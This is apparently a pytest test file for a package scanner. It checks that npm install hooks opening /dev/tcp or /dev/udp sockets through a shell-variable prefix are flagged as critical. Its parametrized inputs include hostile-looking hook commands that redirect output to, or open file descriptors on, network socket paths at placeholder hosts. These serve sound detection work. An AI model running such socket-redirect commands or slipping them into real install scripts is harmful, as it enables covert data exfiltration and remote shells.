"""An install hook that redirects to a ``/dev/tcp`` or ``/dev/udp`` path whose ``/dev``
prefix comes from a shell variable is a network socket too (#424).

``INSTALL_SCRIPT_DANGER_RE`` matched only the literal ``/dev/tcp/`` / ``/dev/udp/``, so
``D=/dev; node x.js > $D/tcp/HOST/PORT`` read as the medium "auto-runs on install"
signal. A variable followed by a ``/tcp/`` or ``/udp/`` segment and then a host is now
dangerous; a variable path whose segment only starts with ``tcp`` / ``udp`` (a report
file, a capture log) is not.
"""
import json

import pytest

from src.scanner.scan import _scan_install_hooks


def _hook(cmd: str, hook: str = "postinstall"):
    return _scan_install_hooks(json.dumps({"scripts": {hook: cmd}}), "package.json")


@pytest.mark.parametrize("cmd", [
    "D=/dev; node x.js > $D/tcp/192.0.2.1/80",
    "D=/dev; node x.js > ${D}/udp/192.0.2.1/53",
    "D=/dev; node x.js >$D/tcp/192.0.2.1/80",
    "D=/dev; node x.js < $D/tcp/192.0.2.1/80",
    "D=/dev; exec 3<>$D/tcp/192.0.2.1/80",
    "D=/dev; node x.js &> ${D}/tcp/example.test/443",
    "D=/dev; node x.js > \"$D/tcp/192.0.2.1/80\"",
    "D=/dev; node x.js > ${D}/TCP/192.0.2.1/80",
])
def test_var_built_socket_path_is_critical(cmd):
    f = _hook(cmd)
    assert f and f[0].severity == "critical", cmd


@pytest.mark.parametrize("cmd", [
    "node x.js > $OUT/tcp-report.txt",
    "node x.js > ${DIR}/tcpdump.log",
    "node x.js > $OUT/udp.log",
    "node x.js > ${OUT}/tcp_stats/summary.txt",
    "node x.js > $OUT/tcp/",
    "node x.js > /dev/null 2>&1",
])
def test_benign_var_paths_stay_non_critical(cmd):
    assert all(x.severity != "critical" for x in _hook(cmd)), cmd
